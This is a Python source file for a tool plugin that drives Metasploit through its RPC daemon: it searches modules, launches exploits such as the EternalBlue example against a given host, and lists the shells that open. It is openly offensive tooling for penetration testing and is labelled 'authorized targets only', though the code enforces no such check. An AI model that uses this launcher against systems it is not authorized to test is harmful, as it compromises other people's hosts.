"""msf — drive Metasploit over its RPC API (search modules, launch exploits).

Connects to a running ``msfrpcd`` (Metasploit's RPC daemon) and lets you search
the module database and run an exploit against a fingerprinted host. Pairs with
`fingerprint`/`vulnscan`: identify a service, search for a matching module, fire.

Start the daemon first, e.g.:  ``msfrpcd -P <password> -S -a 127.0.0.1``
The RPC password comes from the ``password`` parameter or the ``MSF_RPC_PASSWORD``
environment variable. Authorized targets only.
"""
from __future__ import annotations

import os
from typing import AsyncIterator

from ..base import NetTool, run_blocking
from ..models import Category, Danger, Event, Param, ParamType, ToolSpec


class Msf(NetTool):
    spec = ToolSpec(
        id="msf",
        name="Metasploit RPC",
        category=Category.EXPLOIT,
        danger=Danger.OFFENSIVE,
        summary="Search Metasploit modules and launch exploits via msfrpcd.",
        requires=["pymetasploit3"],
        doc="""
        Talks to a running Metasploit RPC daemon (msfrpcd).

        action=search  — list modules matching `query` (name, CVE, platform…).
        action=exploit — run `module` against `target`: sets RHOSTS (and RPORT /
                         PAYLOAD if given), executes, and reports the job and any
                         session that opens.
        action=sessions — list currently open sessions.

        Start the daemon first:  msfrpcd -P <password> -S -a 127.0.0.1
        Provide its password via the `password` param or MSF_RPC_PASSWORD. This is a
        real exploitation path — authorized targets only.
        """,
        params=[
            Param("action", ParamType.CHOICE, default="search",
                  choices=["search", "exploit", "sessions"], help="What to do."),
            Param("query", default="", help="search: text/CVE to match.",
                  placeholder="eternalblue"),
            Param("module", default="", help="exploit: full module path.",
                  placeholder="exploit/windows/smb/ms17_010_eternalblue"),
            Param("target", default="", help="exploit: RHOSTS."),
            Param("rport", ParamType.INT, default=0, help="exploit: RPORT (optional)."),
            Param("payload", default="", help="exploit: payload (optional)."),
            Param("host", default="127.0.0.1", help="msfrpcd host."),
            Param("port", ParamType.INT, default=55553, help="msfrpcd port."),
            Param("ssl", ParamType.BOOL, default=True, help="msfrpcd uses SSL (-S)."),
            Param("password", default="", help="msfrpcd password (or MSF_RPC_PASSWORD)."),
        ],
    )

    async def run(self, **params) -> AsyncIterator[Event]:
        p = self._coerce(params)
        try:
            from pymetasploit3.msfrpc import MsfRpcClient  # type: ignore
        except ImportError:
            yield Event.error("pymetasploit3 not installed — pip install pymetasploit3")
            return

        password = p["password"] or os.environ.get("MSF_RPC_PASSWORD", "")
        if not password:
            yield Event.error("no RPC password — set the password param or MSF_RPC_PASSWORD")
            return

        yield Event.line(f"; connecting to msfrpcd {p['host']}:{p['port']} (ssl={p['ssl']})")
        try:
            client = await run_blocking(
                MsfRpcClient, password, server=p["host"], port=p["port"], ssl=p["ssl"]
            )
        except Exception as exc:  # noqa: BLE001 — connection/auth failures
            yield Event.error(f"could not connect: {type(exc).__name__}: {exc}")
            return

        action = p["action"]
        try:
            if action == "search":
                async for ev in self._search(client, p["query"]):
                    yield ev
            elif action == "sessions":
                async for ev in self._sessions(client):
                    yield ev
            else:
                async for ev in self._exploit(client, p):
                    yield ev
        except Exception as exc:  # noqa: BLE001
            yield Event.error(f"{type(exc).__name__}: {exc}")

    async def _search(self, client, query: str) -> AsyncIterator[Event]:
        if not query:
            yield Event.error("search needs a query")
            return
        results = await run_blocking(client.modules.search, query)
        for r in results[:50]:
            name = r.get("fullname", r.get("name", "?"))
            rank = r.get("rank", "")
            yield Event.line(f"{rank:<10} {name}")
        yield Event.result({"count": len(results)}, text=f"{len(results)} module(s) (showing ≤50)")

    async def _sessions(self, client) -> AsyncIterator[Event]:
        sess = await run_blocking(lambda: client.sessions.list)
        if not sess:
            yield Event.line("; no open sessions")
        for sid, info in sess.items():
            yield Event.line(f"[{sid}] {info.get('type')} {info.get('tunnel_peer')} "
                             f"{info.get('info', '')}")
        yield Event.result({"sessions": list(sess.keys())}, text=f"{len(sess)} session(s)")

    async def _exploit(self, client, p: dict) -> AsyncIterator[Event]:
        module, target = p["module"], p["target"]
        if not module or not target:
            yield Event.error("exploit needs both module and target")
            return
        short = module.split("/", 1)[1] if "/" in module else module
        exp = await run_blocking(client.modules.use, "exploit", short)
        exp["RHOSTS"] = target
        if p["rport"]:
            exp["RPORT"] = p["rport"]
        yield Event.line(f"; exploit {module} -> {target}")
        if p["payload"]:
            result = await run_blocking(lambda: exp.execute(payload=p["payload"]))
        else:
            result = await run_blocking(exp.execute)
        job = result.get("job_id")
        uuid = result.get("uuid")
        yield Event.line(f"; launched — job_id={job} uuid={uuid}")
        yield Event.result({"job_id": job, "uuid": uuid},
                           text="launched — check `action=sessions` for a shell")
